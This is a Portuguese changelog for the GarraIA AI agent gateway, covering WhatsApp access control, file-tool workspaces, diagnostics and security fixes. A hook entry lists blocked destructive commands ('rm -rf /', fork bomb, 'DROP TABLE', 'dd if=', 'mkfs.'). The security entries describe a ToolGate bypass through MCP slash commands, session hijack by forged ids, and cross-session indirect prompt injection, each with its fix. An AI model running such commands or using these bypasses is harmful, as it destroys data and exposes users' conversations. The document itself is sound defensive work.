- `garraia whatsapp status` (e `users`) passam a dizer a admissao (`restrita` ou `ABERTA`, com o default que um desconhecido recebe) e o `--json` ganha `admission` e `default_access`; com a admissao aberta o aviso de "ninguem autorizado" nao sai, porque nao e verdade (#1399).
- `POST /admin/api/whatsapp/access` (e o formulario Add phone do console) valida `identity` com a MESMA regra da CLI, agora no gateway (`whatsapp_linked::numero`): `+` e codigo do pais obrigatorios (formatos BR/US aceitos), 6 a 15 digitos, ou `<digitos>@lid`; entrada invalida da 400 com `error` e `error_code` estavel. Antes a API aceitava numero sem `+`, sem como saber se o codigo do pais veio — e um numero gravado sem ele nunca casa com o remetente (#1403).
- Matriz por principal (`garraia whatsapp access`, `GET /admin/api/whatsapp/access`, pagina WhatsApp Access): ganha as colunas `web` (`web_fetch`), `memory_read` e `memory_write` (pela classe `memory.*`; hoje nenhuma ferramenta nativa a carrega, e por isso a coluna e falsa no piso `search`, que nao a nomeia), ao lado de arquivos, MCP, shell, dispositivos e mensagem — o minimo que a #1411 pede (#1411).
- **`garraia whatsapp allow`, `remove`, `owner` e `unowner` passam a auditar
  (#1414; ADR 0025).** Os comandos legados gravavam `allow`/`owners` no
  `config.yml` sem deixar rastro, e a trilha de `access audit` so contava as
  mutacoes novas (`level`, `write`, `block`, `open`...). Agora cada escrita
  que de fato mudou algo vai para o mesmo `<data_dir>/audit/whatsapp-access.jsonl`,
  com o nome do subcomando como acao (`allow`, `remove`, `owner`, `unowner`;
  `allow --owner` e `allow`, e e o resumo `depois` que diz que o alvo entrou
  como dono), origem `cli`, o usuario do SO como ator e o alvo mascarado
  (`...1234`) — nunca a identidade inteira, chave ou mensagem. Repeticao
  idempotente (autorizar quem ja estava, remover quem nao estava) nao gera
  evento. O passo pos-QR do `link`, que e a mesma escrita do `allow`, audita
  do mesmo jeito. Mudanca gravada com o audit indisponivel sai 73, como nos
  comandos novos; no `link` o exit continua 0 (o vinculo valeu) e o aviso sai
  em stderr.
- **`garra_status` diz se as file tools tem raiz nesta sessao (#1416, #1418).**
  O relatorio ganha o bloco `file_tools` — `ready` (bool), `source`
  (`session_workspace` | `session_working_dir` | `declared` | `none`), `roots`
  (contagem, so quando declaradas) e `means` (so quando `ready = false`: a
  frase que o modelo deve dizer em vez de prometer ler arquivo). Sem caminho
  nenhum, por isso sai inteiro tambem no turno restrito do WhatsApp, onde
  `session.working_dir` e retido. O resolvedor e o mesmo do boot e do
  `/api/diagnostics` (`raizes_das_file_tools`): so le metadado.
- Registro de capacidades (`garra_status`, `/api/diagnostics`, `GET /admin/api/capabilities`): `file_read`, `file_write` e `list_dir` numa sessao sem raiz nenhuma saem como `unavailable` com `reason_code: no_roots`, e `repo_search` sem repositorio como `no_repository`, os dois com a remediacao `/project <nome>` — falta de contexto e um estado distinto de negada pela politica (que continua vencendo) e de nao configurada (#1416, #1381, #1387).
- **Ferramenta registrada mas nao operacional fica fora da lista chamavel
  do modelo (#1425, opcao B; #1418).** `Tool::disponibilidade()` diz se a
  ferramenta esta utilizavel AGORA; o runtime consulta isso ao montar a
  lista de cada turno (junto com o portao de nome e classe) e antes de
  despachar: se o modelo pedir pelo nome uma ferramenta indisponivel, ela
  nao roda e a explicacao volta como resultado de ferramenta, com codigo
  (`not_configured`, `channel_offline`, ...) e motivo, distinta de "negada
  pela politica". `telegram_send` e a primeira a usar: so e chamavel com o
  Telegram configurado na config viva e conectado; desligar o canal na
  config tira a tool na mensagem seguinte, sem restart. `NoRoots` das file
  tools ganha mensagem propria e acionavel — "nenhuma raiz esta configurada
  para esta sessao ... selecione um projeto com `/project <nome>` ou
  configure `agent.file_roots`" — em vez da recusa generica de caminho
  fora das raizes (que continua identica para "fora" e "nao resolveu",
  sem oraculo de existencia).
- **O `garra whatsapp link` termina mostrando a politica de acesso em vigor (#1429).**
  O wizard fechava com "pronto para receber mensagens" sem dizer quem, afinal, podia
  falar com o GarraIA por aquele WhatsApp: as contagens so apareciam no meio do
  fluxo, e quem acabara de parear (ou de re-vincular um aparelho com `allow` herdado)
  saia sem ver o portao. Agora, antes da linha final, ele imprime o MESMO resumo do
  `garra whatsapp access` — canal, perfil de execucao, admissao, default do
  desconhecido, grupos, contagens e cada principal com piso, nivel e o que pode de
  fato, identidades so pelos quatro ultimos digitos, nunca o numero inteiro. E a
  mesma funcao de formatacao da outra tela, e nao uma segunda copia; com o portao
  vazio o aviso de "ninguem autorizado" sai uma vez so, como linha final.
- **O runbook de release ganha um gate de dogfood manual antes do tag
  (#1439).** `docs/releasing.md` §1.5 fixa a matriz que alguem com maquina e
  telefone executa contra o candidato — instalacao limpa nos dois
  instaladores, WhatsApp de ponta a ponta, restart sem QR, `update` e
  `rollback`, os bundles do desktop, isolamento do workspace por sessao e
  diagnostico sem aviso espurio — com data, sistema e executor registrados no
  corpo da PR de release. Linha sem data, release nao sai. E a resposta ao
  padrao das v0.4.4/v0.4.5, verdes no CI e quebradas no caminho real; a
  automacao do que da para automatizar segue na #1426.
- **iMessage: o campo da sala chama-se `room_id` (#1461).** Ele sempre foi
  `message.cache_roomnames` do `chat.db` (`chat<digitos>`, o identificador que
  o servidor gera e que iguala `chat.chat_identifier`), nunca o
  `chat.display_name` que os participantes renomeiam — mas chamava-se
  `group_name`, e foi esse nome que fez uma revisao de seguranca ler
  "texto livre renomeavel" onde ha um id estavel. Rename puro, sem mudanca de
  comportamento; o doc do campo diz o que ele e e o que nao e.
- **Instalacao limpa nao nasce com aviso espurio no `/api/diagnostics`
  (#1471).** `tools.bash` com `agent.sandbox.mode = off` — o default
  documentado do perfil `standard` — passa de `warning` a `not_configured`,
  com o mesmo passo de como ligar o sandbox (fora de unix, idem); sandbox
  configurado e inutilizavel (sem binario, sem backend, ssh, tool elevada ou
  fora da allowlist) continua `warning`. `runtime.channels` sem canal de
  mensageria passa de `warning` a `not_configured`: chat web, CLI e API nao
  entram no registry de canais e o WhatsApp vinculado tem a linha
  `whatsapp.linked`; o passo antigo mandava procurar erro de registro de um
  canal `web` que nunca existiu ali, e o novo diz como declarar um canal.
- **Quality Ratchet: `runtime.rs` volta para baixo da baseline (#1254, plan
  0064).** O `mod tests` de `crates/garraia-agents/src/runtime.rs` (6 763 das
  10 881 linhas, o maior `.rs` do repositorio) vira `runtime/tests/`, um
  arquivo por tema com ate ~530 linhas — nao um `runtime_tests.rs` unico,
  porque o ratchet conta todo `.rs` rastreado e tambem quantos passam de
  700/1500/2500 linhas. Os submodulos aninhados viram arquivos irmaos sem
  mudar de caminho; helpers ficam `pub(super)` no tema que os criou. As tres
  guardas que varrem o fonte leem agora um `runtime.rs` que e so producao. O
  mesmo para `tools/repo_search_tool.rs` (840 → 433, testes em
  `repo_search_tool/tests.rs`) e para o smoke `tests/whatsapp_smoke.rs` da
  CLI (822 → 418 + `whatsapp_smoke_acesso.rs`), os dois que tinham cruzado as
  700 linhas desde a baseline. `max_file_lines` 10 881 → 6 901 e
  `files_over_700` 114 → 112; `files_over_1500`/`_2500` seguem um acima da
  baseline por `garraia-cli/src/whatsapp/acesso.rs` (1 650) e
  `garraia-cli/src/whatsapp/tests.rs` (3 726), registrados para decisao.

### Fixed
- **Sessao sem projeto ganha um workspace seguro em vez de nenhuma raiz (#1378).** Uma
  sessao do WhatsApp recem-vinculada nasce com `working_dir = null`. Com
  `agent.file_roots` vazio — o default de toda instalacao limpa — o conjunto de raizes
  do jail das file tools ficava vazio, e vazio significa negar tudo (#1244): `file_read`,
  `file_write` e `list_dir` apareciam registradas, o modo as anunciava, e toda chamada
  voltava recusada. A capability existia no papel e nao existia na pratica. Agora, quando
  nada foi declarado, a raiz default e `<data_dir>/workspace/<sessao>` — um subdiretorio
  **por sessao** dentro do endereco que o ADR 0024 ja nomeia como o workspace do proprio
  Garra —, igual nos dois perfis de execucao:
  `execution.pod_root` muda so a raiz do servidor MCP `filesystem` e **nao** e herdado
  pelas file tools nativas. O boot cria esse diretorio — e **so** ele: uma raiz
  declarada com typo continua nao sendo materializada, para nao plantar diretorio no host
  por efeito colateral da subida. **Nunca** `/` e **nunca** o `$HOME`: um caminho mais
  largo segue sendo escolha explicita do operador. Nada muda para quem declarou raiz em
  `agent.file_roots` ou em `GARRAIA_FILE_ROOTS` — a declaracao vence e o default nem e
  consultado —, caminho fora da raiz continua recusado com a mesma mensagem unica, e se
  o workspace nao puder ser criado o jail volta ao fail-closed anterior, com aviso no
  boot. O `/api/diagnostics` passou a trazer a linha `files.workspace`, que diz qual e o
  workspace efetivo e **por que** ele e esse (declaracao do operador, workspace padrao,
  ou nenhuma raiz). O workspace novo nasce `0700` (so o dono), um symlink plantado no
  lugar dele e recusado em vez de seguido — senao o jail herdaria o alvo do link, que
  poderia ser justamente `/` ou o `$HOME` —, e a linha do `/api/diagnostics` relativiza
  o caminho tambem quando o `data_dir` passa por symlink, onde antes ela caia no
  fallback e imprimia o caminho absoluto do host numa rota auth-free. Vale notar que
  este default tambem passa a alcancar a `RunTestsTool`: a combinacao `file_write` +
  `run_tests` que a #1272 (SANDBOX-1) marca como adjacente ao shell do host agora tem
  um diretorio onde operar, dentro do jail.

  **O workspace padrao e isolado por sessao (#1449).** A primeira versao desta correcao
  punha `<data_dir>/workspace` como raiz **fixa** do jail, e raiz fixa e a mesma para
  toda sessao, canal e principal: um contato do WhatsApp escrevia ali e o turno de outro
  lia. Isso e disclosure cross-principal, e tambem um vetor persistente de injecao
  indireta — conteudo escrito por um principal voltando no contexto de outro sem passar
  pelo guard de entrada. Agora o workspace padrao nao e raiz do jail: ele e o **pai** de
  um subdiretorio por sessao, e e esse subdiretorio que entra como `working_dir` da
  chamada, pelo mesmo mecanismo (`session_dir`) que uma sessao com projeto ja usava desde
  a #1244. No caso "workspace padrao" o jail fica literalmente sem raiz fixa, entao a
  sessao A nao tem como alcancar o diretorio da sessao B — nem o pai, que enumeraria as
  sessoes existentes. O nome do subdiretorio e um hash do identificador da sessao, e nao
  o identificador: hashear e o que impede tanto `..`/separador de caminho vindos de um id
  nao confiavel quanto gravar em disco (e no log) um identificador que no WhatsApp e o
  contato. O diretorio de cada sessao nasce preguicosamente, fecha em `0700`, e recusa
  symlink no lugar dele — inclusive no pai, verificado de novo no momento do uso —, caindo
  no mesmo fail-closed de sempre em vez de herdar o alvo do link. Raiz declarada em
  `agent.file_roots`/`GARRAIA_FILE_ROOTS` continua vencendo sozinha, **sem** escopo por
  sessao: um diretorio compartilhado ali e escolha explicita do operador. A linha
  `files.workspace` do `/api/diagnostics` passa a mostrar `<data_dir>/workspace/<sessao>`,
  sem nunca publicar o identificador da sessao.

  O `working_dir` sintetizado alcanca toda invocacao de ferramenta, nao so as quatro file
  tools: `bash` (sandboxed), `git_diff`, `code_review` e `repo_search` tambem passam a
  operar dentro do diretorio da sessao. No `bash` sandboxed isso troca a recusa
  fail-closed de antes (mount vazio sem `working_dir`, #1272 SANDBOX-2/5) por execucao
  de verdade dentro de um diretorio novo e vazio; fora do sandbox, e nas outras tres
  tools, o efeito e estritamente mais estreito — antes caiam no CWD do processo do
  gateway, que expunha o checkout onde o gateway roda.
- **`repo_search` recusa na hora quando nao ha repositorio ativo (#1380).** Sem
  `working_dir` a busca herdava o diretorio do processo e varria a arvore inteira ate
  estourar o timeout de 15s, para no fim nao responder nada util — o caso da sessao
  remota sem projeto selecionado, em que o diretorio do processo e `/`, o `$HOME` ou o
  diretorio de dados. Agora a tool usa o `RepoDir::decidir` para separar os dois
  sentidos de "sem working_dir": o diretorio herdado que E (ou esta dentro de) um
  repositorio segue sendo buscado, como no `garra chat` local; sem `.git`/`.hg`/`.svn`/
  `.jj` nele ou acima dele, a resposta sai em milissegundos, dizendo onde a tool olhou
  e que basta selecionar um projeto. Sessao que escolheu um `working_dir` nao muda de
  comportamento. Num turno restrito (o piso `search` dos canais remotos, o mesmo em que
  o `garra_status` retem `session.working_dir`) a recusa nao cita o caminho do host; o
  operador local continua vendo onde a tool olhou, porque ali o caminho e acionavel.
  Para isso o runtime passou a publicar o bit de "turno restrito" para toda ferramenta,
  e nao so para o `garra_status`. Mudanca de
  comportamento: uma arvore de codigo SEM metadado de VCS no diretorio do processo (por
  exemplo um `COPY` de container ou um tarball exportado) era buscavel e agora recebe a
  recusa — selecione o projeto (defina o `working_dir` da sessao) para buscar nela.
- **`garra_status` explica o que `withheld` significa (#1382, #1387).** O relatorio
  ja retinha o que so interessa ao operador num turno restrito e listava os campos
  retidos em `withheld`, mas nada dizia ao modelo como ler isso: um campo retido sai
  `null`, e com `mcp_servers: null` o modelo respondia que este Garra nao tem MCP. A
  `description()` da tool e o proprio relatorio (campo `withheld_means`, presente so
  quando ha algo retido) agora dizem que campo citado em `withheld` esta OCULTO POR
  POLITICA desta conversa, e nunca deve ser lido como capacidade ausente, desligada ou
  nao suportada. O texto tambem nao afirma o contrario: `withheld` e lista fixa, entao
  o `null` significa apenas "nao divulgado nesta conversa" e nao prova que o recurso
  exista. A nota de sistema que acompanha a tool (`NOTA_GARRA_STATUS_PT`/`EN`, no
  `runtime.rs`) carregava a mesma afirmacao na forma curta ("e nao esta ausente") e foi
  corrigida junto, para que prompt e relatorio nao digam coisas diferentes sobre o mesmo
  campo. Nenhum dado novo e exposto: e so honestidade de texto sobre o que o relatorio
  ja fazia.
- **`garra whatsapp allow '*'` diz por que nao vale (#1389).** O curinga caia no
  erro generico de caractere ("o numero so pode ter digitos"), que faz um recurso
  inexistente parecer erro de digitacao. Agora ha uma variante propria: a mensagem
  explica que este canal nao tem "autorizar todo mundo" e que o portao e
  fail-closed, identidade a identidade. O exit code segue 65 e a semantica de
  acesso aberto continua NAO implementada.
- WhatsApp pessoal: ligar ou desligar os grupos pela secao `access` (`garraia whatsapp access groups on/off`, console) passa a valer na mensagem seguinte, nos dois sentidos — o filtro de grupo usava os settings do boot, entao ligar so valia depois de um restart e desligar a quente nao impedia o turno do grupo. Testes ponta a ponta provam tambem que mensagens concorrentes a trocas de politica viram turno ou recusa uma vez so, sem janela de portao aberto, que promover/rebaixar/remover valem na mensagem seguinte e que no grupo manda a politica do grupo, nunca o nivel de quem fala (#1412, #1423).
- **`garraia stop` nao trata mais um zumbi como processo vivo (#1426).**
  Achado pelo dogfood em container limpo: quando o pai do daemon nao colhe
  filhos (um container cujo PID 1 e `sleep`, um `docker exec` sem
  `--init`), o gateway encerrava limpo no SIGTERM — o `garraia.log` termina
  em "gateway shut down gracefully" — mas virava zumbi, e `kill(pid, 0)`
  continuava devolvendo 0. O `stop` entao esperava os 5 s de graca, mandava
  SIGKILL e anunciava "survived SIGTERM and SIGKILL" de um processo ja
  morto. No Linux, `is_process_running` agora le o estado em
  `/proc/<pid>/stat` e um `Z` conta como parado; fora do Linux o
  comportamento e o de sempre. Teste de unidade forka um filho, espera ele
  virar zumbi de fato e exige `false`.
- **Diagnostics separa "nunca configurado" de "quebrado" (#1437).** O
  `GET /api/diagnostics` tinha quatro estados (`ok`/`warning`/`error`/`skipped`)
  e um subsistema opcional que o operador nunca montou saia igual a um
  subsistema montado e falhando: uma instalacao local recem-feita acendia
  amarelo por TLS ausente, por `.env` inexistente e por um `GARRAIA_JWT_SECRET`
  que o proprio texto da linha chamava de opcional. Entram duas variantes
  **aditivas** — `disabled` (ha um interruptor e ele esta desligado: modo voz)
  e `not_configured` (subsistema opcional que esta instalacao nunca montou:
  TLS, `.env`, secret de JWT, tokens de Telegram/Discord, aparelho de WhatsApp
  vinculado). As quatro originais mantem nome e significado, e as tres neutras
  (`skipped`, `disabled`, `not_configured`) nunca tiram o agregado do relatorio
  de `ok`. O console mostra as neutras em cinza, com o estado por extenso ao
  lado do rotulo, e trata status desconhecido como neutro — nunca como erro.
- **`cargo clippy -D warnings` limpo no stable 1.95 (#1447).** Duas
  expressoes booleanas pre-existentes disparavam `clippy::nonminimal_bool`
  a partir do rustc 1.95: o predicado de `retain` em
  `whatsapp_linked.rs` (De Morgan) e uma asserção de teste em
  `safety_gate.rs` (`!x.is_ok()` → `x.is_err()`). Sem mudanca de
  comportamento; nenhum `#[allow(...)]` novo.
- **Hook `pre-tool-use` deixa de bloquear toda remocao por caminho (#1453).**
  Os padroes `rm -rf /`, `rm -rf ~` e `rm -rf ./` eram casados como substring
  literal, entao `rm -rf /tmp/scratchpad/x` e `rm -rf ./pintest` — limpezas
  legitimas de uma rodada autonoma — caiam como "comando perigoso". O `rm`
  passa a ser julgado por uma regex ancorada no ALVO: raiz, home (`~`,
  `$HOME`), diretorio atual e pai, sozinhos ou com glob, precedidos de
  qualquer flag (`-rf`, `-r -f`, `--`) e de `sudo`/`xargs`/`&&`. Um caminho
  DENTRO desses diretorios nao casa. Os demais padroes literais (fork bomb,
  `DROP TABLE`, force push em `main`, `dd if=`, `mkfs.`) continuam iguais, e
  `scripts/test-hooks.sh` ganha os casos dos dois lados.
- **CI volta a subir o MinIO sem depender de registry (#1458).** O Docker Hub
  removeu `minio/minio` (#1230), o quay.io passou a exigir login para toda tag
  em 2026-09-24 e o `dl.min.io` responde 410 — o check obrigatorio `Clippy
  Linting` falhava no `docker pull` em toda PR, e o retry do #1457 nao tinha
  como ajudar. Agora `scripts/ci/build-minio-image.sh` compila o `minio` a
  partir da tag upstream fixada (`RELEASE.2025-02-28T09-55-16Z`, commit
  conferido antes do build, tag movida e recusada), embala em
  `debian:bookworm-slim` e etiqueta a imagem com o `nome:tag` que o
  testcontainer procura — que so faz pull quando a imagem nao existe
  localmente. O binario compilado fica no cache do Actions por tag, entao so
  o primeiro run depois de um bump paga o build. O `docker-compose.minio.yml`
  de dev usa o mesmo script e deixa de depender da imagem do `mc`, tambem
  fechada: o bucket passa a ser criado com o `aws-cli`.
- **As raizes das file tools sao resolvidas uma vez, no boot (#1459).** O
  `/api/diagnostics` (rota auth-free) e o `garra_status` chamavam
  `raizes_das_file_tools` a cada request/chamada: um `canonicalize` por raiz
  declarada e um `warn!` por raiz que nao resolve, amplificaveis por quem
  quisesse. Agora o `AppState` guarda o resultado calculado na subida, da
  mesma config e pela mesma funcao que monta o jail, e as duas superficies
  leem dele — descrevendo o jail que o turno usa, e nao o disco do momento.
  Guardas de fonte impedem a volta do padrao.
- **O workspace padrao e o diretorio de cada sessao nascem fechados em `0700`
  no proprio `mkdir` (#1463).** Antes o diretorio era criado com a umask do
  processo (tipicamente `0755`) e so depois fechado por `set_permissions`, com
  uma janela em que qualquer usuario local o lia; e o `create_dir_all` seguia
  um symlink plantado no proprio caminho. Agora a criacao e de um componente
  so, ja com o modo certo, e um link no caminho faz o `mkdir` falhar em vez de
  ser seguido. A sequencia symlink → nao-diretorio → mkdir passa a existir uma
  unica vez, em `SessionWorkspace::garantir_raiz`, chamada pelo boot do
  gateway (para `<data_dir>/workspace`) e pelo turno (para o subdiretorio da
  sessao), em vez de duas copias que podiam divergir (#1460). O boot cria o
  `data_dir` antes, porque numa instalacao limpa ele ainda nao existe nesse
  ponto. A guarda de fonte que exige um unico ponto de montagem de
  `ToolContext` em `runtime.rs` passa a casar o construtor em qualquer forma
  (numa linha so, com caminho de modulo, com `..base`), e nao so a linha exata
  `ToolContext {` (#1464).
- WhatsApp pessoal: `access.groups.enabled: false` escrito a mao na config passa a VENCER o `reply_in_groups: true` legado (antes o legado ganhava em silencio e o canal seguia respondendo em grupo, sem teto); a precedencia gera aviso no boot/`config check` e esta na ADR 0025 (#1501).
- **`garra mcp-server` volta a entregar as tools ao Claude Code (#1518).** Quem
  negocia a spec MCP `2026-07-28` (o Claude Code, via `server/discover`) valida
  o `tools/list` contra o schema novo, que torna `ttlMs` e `cacheScope`
  obrigatorios (SEP-2549). O rmcp 3.x (#1162) modela os dois como `Option` e o
  `ListToolsResult::with_all_items` os deixa fora do fio, entao o cliente
  recusava a lista inteira ("Invalid result for tools/list") e o `/mcp`
  mostrava o servidor conectado, mas sem nenhuma tool. O handler agora manda
  `ttlMs: 0` e `cacheScope: "private"` quando a versao negociada e
  `2026-07-28` ou mais nova; peer legado segue recebendo o `tools/list` de
  antes, byte a byte.
- **`codeql-rekey-ledger.py` casa a linha do sink dentro do span do alerta.** O
  CodeQL reporta o span do statement (`start_line`..`end_line`) e o ledger
  ancora a linha do sink, que num `println!` multi-linha e a ultima do span; o
  rekey comparava `start_line` exato e deixava a duplicata aberta como "sem
  entrada" — foi o que manteve o alerta #176 (mesmo sink do #173 dispensado,
  `garra whatsapp link`) aberto desde a v0.4.5. Agora a regra e a mesma do
  `codeql-reapply-dismissals.sh`, com testes, e o ledger reaponta #173 → #176.

### Security
- **Ferramenta MCP nao vira mais slash command, que era bypass do ToolGate (#1386).**
  O boot registrava um comando `/mcp_<tool>` por ferramenta MCP conectada, e o
  fechamento desse comando chamava `McpManager::call_tool` direto — sem
  `ToolGate`, sem o modo da sessao, sem `ToolApproval` e sem `HardwareGate`. O
  unico controle era o `Role::User` do comando, que todo mundo tem: uma sessao
  criada em modo `search` (read-only) executava ferramenta de mutacao por
  `POST /api/sessions/{id}/messages`, e `GET /api/slash-commands` listava os
  nomes de graca. O caminho legitimo nao muda — as ferramentas MCP continuam
  chegando ao modelo pelo `AgentRuntime`, despachadas atras do `ToolGate`.
- **Leitura de sessao por id separada em cliente e operador (#1462, opcao 3).**
  `GET /api/sessions/{id}/history` devolvia o historico verbatim de qualquer
  sessao em memoria — e a de um canal esta em memoria no caso normal, porque
  a hidratacao do canal a poe la —, numa rota `/api/*` auth-free por padrao,
  sem LLM no meio e com ids adivinhaveis por construcao. Agora a leitura de
  **cliente** por id (`GET /api/sessions`, `GET /api/sessions/{id}/history`,
  `DELETE /api/sessions/{id}` e o `resume` sem token do `/ws`) so alcanca
  sessao das superficies locais do operador (`api`, `vscode`, `web`,
  `parrot`), como a escrita ja fazia desde a PR #1468, e a regra mora num
  lugar so (`AppState::sessao_da_api`): sessao de canal ou do mobile responde
  o mesmo `404 session not found` de id inexistente, byte a byte, e nao e
  hidratada, desconectada nem listada — em memoria e no `sessions.db`. A
  leitura do **operador** ganha `GET /admin/api/sessions/{id}/history`
  (cookie do `/admin` + `manage_sessions`; `viewer` recebe 403), que le
  qualquer sessao, em memoria ou so no disco, sem hidratar — a hidratacao
  reescreveria a linha do canal — e registra cada leitura na auditoria. O
  Export da pagina Sessions do Web Console passa a usar essa rota (e a
  listagem administrativa) quando o navegador esta logado no `/admin`; sem
  login, mostra so as sessoes locais e diz onde entrar. O historico do mobile
  (`GET /chat/history`) continua vindo do `sub` do JWT — cada usuario le so a
  propria sessao.
- **Um `session_id` escolhido pelo cliente deixa de alcancar a sessao de
  outra superficie (#1462).** `POST /v1/chat/completions` aceitava
  `X-Session-Id` verbatim e `POST /api/sessions/{id}/messages` aceitava o id
  no caminho, e nenhum dos dois conferia de quem era a sessao: um id forjado
  — `whatsapp-linked-<numero>`, `telegram-<chat>`, adivinhaveis por
  construcao — hidratava a conversa da vitima (resumo + ate 100 turnos) para
  dentro do request do atacante e gravava o turno dele na conversa dela. Por
  id, agora so se alcanca sessao das superficies locais do operador (`api`,
  `vscode`, `web`, `parrot`); sessao de canal com humano do outro lado ou do
  mobile responde `404 session not found` sem confirmar que existe, e nao e
  hidratada nem escrita. (A leitura por id, `GET /api/sessions/{id}/history`,
  foi fechada em seguida pela opcao 3 — ver o item irmao desta secao.)
- **`/api/diagnostics` nao publica mais caminho absoluto do host para raiz
  do MCP `filesystem` fora do `data_dir` (#1465).** As linhas
  `execution.profile` (em `isolated-pod`) e `mcp.filesystem_root` caiam no
  fallback que imprimia o caminho como esta — no caso legado mais comum, o
  `$HOME` do host com o nome de usuario — numa rota auth-free. Agora uma raiz
  fora do `data_dir` sai so como contagem (`1 fora do data_dir`), e a raiz
  ofensora e apontada pela posicao na lista do servidor (`raiz #2 do servidor
  filesystem`), nunca pelo caminho; e a mesma regra que `files.workspace` ja
  aplicava a raiz declarada. O caminho continua no `mcp.json`/`config.yml` e
  no log de boot.
- **Chamadas MCP de filesystem confinadas ao jail da sessao (#1482, nucleo da
  #1383).** Em `standard` a raiz do servidor `filesystem` autoprovisionado e
  `<data_dir>/workspace`, o pai de todo diretorio de sessao (#1449); com a
  leitura MCP liberada no piso `search` (#1384), um contato admitido listava
  o pai e lia o que o agente escreveu para outra pessoa. Agora `McpTool`
  passa `path`/`paths`/`source`/`destination` das operacoes de filesystem pelo
  MESMO `FileJail` das file tools nativas, com o `working_dir` da sessao;
  caminho relativo resolve contra o diretorio da sessao; fora do jail a recusa
  e a frase unica das tools nativas; `list_allowed_directories` responde as
  raizes efetivas da sessao sem chamar o servidor. O gateway entrega o jail ao
  `McpManager` no boot (guarda de fonte); a CLI local segue sem jail.
- Ledger CodeQL (`docs/security/codeql-suppressions.{md,json}`): a entrada do alerta #174 (`rust/path-injection`, `bridge.rs:639`, caminho sob o diretorio da ponte derivado do `data_dir` da config) passa a ser o #179 — o GitHub fechou o #174 como fixed quando o sink mudou de linha e abriu o #179 no mesmo lugar; justificativa preservada e re-conferida no SARIF, sem supressao nova.
- **`mascarar_numeros_longos` agora cobre telefone com separador comum (#1514).**
  A funcao que o `RedactingWriter` usa para mascarar PII em log so contava
  sequencia **contigua** de 10+ digitos: um telefone com espaco, hifen ou
  parenteses (`"55 11 98765 4321"`, `"55-11-98765-4321"`,
  `"+55 (11) 98765-4321"`, o celular BR com o nono digito separado
  (`"55 11 9 8765 4321"`) e o celular NANP com DDI separado
  (`"+1 555 123 4567"`) atravessava inteiro. Achado por um `test-engineer`
  durante a revisao independente do PR de #1513. A ponte entre grupos exige
  que o grupo ancora nao esteja colado a letra nem seja parte de um UUID,
  rejeita grupo colado a letra do outro lado, para de crescer assim que o
  total ja basta, exige que ao menos um grupo tenha 4+ digitos, e recusa —
  so depois de a ponte parar de crescer, avaliando os grupos completos —
  intervalo numerico (`"100000-200000"`) e numero com separador de milhar
  (`"1 234 567 890"`). Para na hora se o trecho ja fechado for uma data
  (`AAAA-MM-DD`, a forma que o `CLAUDE.md` manda usar em prosa narrativa, ou
  `DD-MM-AAAA`), a menos que a ponte, espiando adiante ate o que resta do
  teto de grupos, alcance um grupo de 4+ digitos que complete um telefone
  plausivel (`"55-11-98-76-5432"`).
  Revisado em tres rodadas por `code-reviewer` e `security-auditor`
  independentes: a primeira versao publicada tinha uma regressao na
  protecao de UUID e nao cobria os formatos de celular BR/NANP mais comuns;
  a segunda corrigiu isso mas criou uma regressao nova (apagava todo
  celular NANP) e nao fechava de vez o bypass por prefixo de data; a
  terceira corrigiu ambos e recebeu veredito MERGE_READY (risco R1), com
  duas limitacoes residuais aceitas e documentadas em codigo: um numero
  real cujos grupos apos o primeiro sejam todos de exatamente 3 digitos
  ainda escapa (indistinguivel de numero com separador de milhar sem
  contexto semantico), e uma combinacao especifica de data + numero curto +
  grupo de 4+ digitos pode ser sobre-mascarada (nunca vaza, so reduz
  legibilidade de log). Nao cobre numero partido entre duas
  `MessagePart::Text` diferentes — isso fica para quem redige o conteudo
  agregado, fora do escopo desta funcao.

## [0.4.5] - 2026-09-22

Release que tira o `bash` irrestrito das superficies sem humano no laco e faz
funcionar o que a v0.4.4 deixava pela metade: o "sim" a um pedido de
confirmacao, o onboarding do WhatsApp pessoal e o MCP `filesystem` de uma
instalacao nova. A correcao P1 e a #1272: em `execution.profile = standard` o
`garraia mcp-server` e o gateway so registram `bash` dentro de um sandbox
`docker` ou `podman` valido, com todo comando no container e sem fallback para
o host. Com o sandbox desligado (o default), com `ssh` ou sem o binario, a tool
nao existe; antes, um `cat /etc/shadow` pedido pelo modelo rodava no host.
Poder total no host so em `isolated-pod` explicito, nunca por deteccao de
container. O `run_tests` do gateway segue a mesma regra, o container ganha
`--cap-drop ALL`, `--pids-limit 512` e o uid do operador, o git de
`git_diff`/`code_review` nao executa programa plantado no repositorio e
`file_write` recusa caminho com `.git`. Instalacoes existentes continuam
subindo: o boot avisa uma vez, o `/api/diagnostics` ganha o check `tools.bash`,
e o `garraia chat`, onde o humano confirma no terminal, nao muda.

O "sim" volta a aprovar em todo canal com um humano do outro lado (#1343): o
pedido pausado fica em memoria e a mensagem seguinte, se for inteira uma
palavra de aprovacao, roda o pedido uma vez, dentro de 5 minutos, so se vier do
mesmo remetente, na mesma sessao e no mesmo canal. Aprova a mesma conexao no
Web Console e no desktop, o `sub` do JWT no app mobile, o id da plataforma nos
canais de mensagem, o terminal no `garraia chat` e, em `/v1/chat/completions`,
o dono com o mesmo `Authorization` e a mesma `X-Session-Id` nos dois requests.
Em grupo, o "sim" de outro membro nao aprova e encerra o pedido; qualquer
mensagem no meio tambem encerra (#1340), e reiniciar o gateway cancela os
pendentes. O pedido chega ao humano sem o marcador interno (#1373), e o log
passa a mascarar o telefone de quem fala pelo WhatsApp e pelo Signal.

No WhatsApp pessoal, o `garraia whatsapp link` pergunta quem pode falar com o
GarraIA e so diz "pronto" com alguem autorizado (#1345); o novo
`garraia whatsapp allow <numero> [--owner] [--yes]` autoriza sem terminal, com
dono so em `isolated-pod`, e o gateway rele `allow`, `owners` e `enabled` a
cada mensagem. Depois de um `garraia update`, o gateway regrava no boot a ponte
embutida no binario e so roda `npm ci` quando nada prova que a arvore instalada
e a do lock (#1373). O MCP `filesystem` de instalacao nova fixa a versao do
pacote, se recupera uma vez de um cache do npx corrompido e, esgotadas as
tentativas, loga o erro uma vez so (#1346). O `garra_status` chega aos modos
restritos, enxerga o `whatsapp_linked` e os canais push com o status do
`/api/channels`, e o modelo e instruido a consulta-lo antes de negar acesso a
um canal (#1347). Em turno restrito ou em sessao que nao e provadamente do
operador (WhatsApp, app mobile, A2A), o relatorio retem o que e do operador e
lista o que reteve em `withheld`.

O boot passa a recusar o que falharia aberto. Um bind exposto sem credencial de
gateway sai com exit 78 antes do socket, antes do fork e antes de o `restart`
derrubar o daemon (#1261); a saida e `garraia init`, `gateway.api_key`, a nova
